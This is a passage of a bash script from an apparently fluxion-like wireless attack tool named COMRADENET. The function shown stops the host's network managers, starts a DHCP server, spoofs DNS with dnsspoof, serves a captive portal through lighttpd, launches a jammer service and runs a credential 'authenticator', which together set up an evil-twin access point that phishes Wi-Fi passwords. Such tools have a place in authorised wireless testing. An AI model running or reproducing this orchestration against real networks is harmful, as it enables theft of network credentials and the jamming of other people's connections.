        service network-manager stop &>> $COMRADENETOutputDevice
        service networkmanager stop &>> $COMRADENETOutputDevice
        CaptivePortalDisabledNetworkManager=1
      else
        echo "No network managers appear to be running." >> $COMRADENETOutputDevice
      fi
      if service systemd-resolved status &>> $COMRADENETOutputDevice; then
        service systemd-resolved stop &>> $COMRADENETOutputDevice
        CaptivePortalDisabledResolveD=1
      else
        echo "No DNS resolvers appear to be running." >> $COMRADENETOutputDevice
      fi
    fi
  fi

  captive_portal_start_interface


  echo -e "$COMRADENETVLine $CaptivePortalStartingDHCPServiceNotice"
  # kea-dhcp4's PID file, lock file and lease file all live under paths
  # (/run/kea, /run/lock/kea, /var/lib/kea) that are normally created by
  # systemd's RuntimeDirectory=/StateDirectory= when the packaged service
  # unit starts. Since we invoke the binary directly, create them ourselves
  # or startup fails; KEA_LOCKFILE_DIR must match for the same reason, as
  # it's also what the distro's kea-dhcp4 AppArmor profile expects.
  mkdir -p /run/kea /run/lock/kea /var/lib/kea
  # Clear any previous log entries
  > "$COMRADENETWorkspacePath/clients.txt"
  comradenet_window_open CaptivePortalDHCPServiceXtermPID \
    "COMRADENET AP DHCP Service" "$TOPLEFT" "black" "#CCCC00" \
    "KEA_LOCKFILE_DIR=/run/lock/kea kea-dhcp4 ${COMRADENETDebug:+-d }-c \"$COMRADENETWorkspacePath/kea-dhcp4.conf\" 2>&1 | tee -a \"$COMRADENETWorkspacePath/clients.txt\""
  echo "DHCP Service: $CaptivePortalDHCPServiceXtermPID" \
    >> $COMRADENETOutputDevice

  echo -e "$COMRADENETVLine $CaptivePortalStartingDNSServiceNotice"
  comradenet_window_open CaptivePortalDNSServiceXtermPID \
    "COMRADENET AP DNS Service" "$BOTTOMLEFT" "black" "#99CCFF" \
    "dnsspoof -i ${CaptivePortalAccessInterface} -f \"$COMRADENETWorkspacePath/hosts\""
  echo "DNS Service: $CaptivePortalDNSServiceXtermPID" \
    >> $COMRADENETOutputDevice

  echo -e "$COMRADENETVLine $CaptivePortalStartingWebServiceNotice"
  # Clear any previous log entries
  > "$COMRADENETWorkspacePath/lighttpd.log"
  # Run lighttpd with -D (foreground, no fork) so $! captures the real PID.
  lighttpd -D -f "$COMRADENETWorkspacePath/lighttpd.conf" \
    &>> $COMRADENETOutputDevice &
  CaptivePortalWebServicePID=$!

  comradenet_window_open CaptivePortalWebServiceXtermPID \
    "COMRADENET Web Service" "$BOTTOM" "black" "#00CC00" \
    "tail -f \"$COMRADENETWorkspacePath/lighttpd.log\""
  echo "Web Service: $CaptivePortalWebServiceXtermPID" \
    >> $COMRADENETOutputDevice

  captive_portal_start_jammer_service
  echo "Jammer Service: $CaptivePortalJammerServiceXtermPID" \
    >> $COMRADENETOutputDevice

  echo -e "$COMRADENETVLine $CaptivePortalStartingAuthenticatorServiceNotice"
  comradenet_window_open CaptivePortalAuthenticatorServiceXtermPID \
    "COMRADENET AP Authenticator" "$TOPRIGHT" "black" "#CCCCCC" \
    "$COMRADENETWorkspacePath/captive_portal_authenticator.sh"
  echo "Auth Service: $CaptivePortalAuthenticatorServiceXtermPID" \
    >> $COMRADENETOutputDevice
}

# COMRADENETSCRIPT END
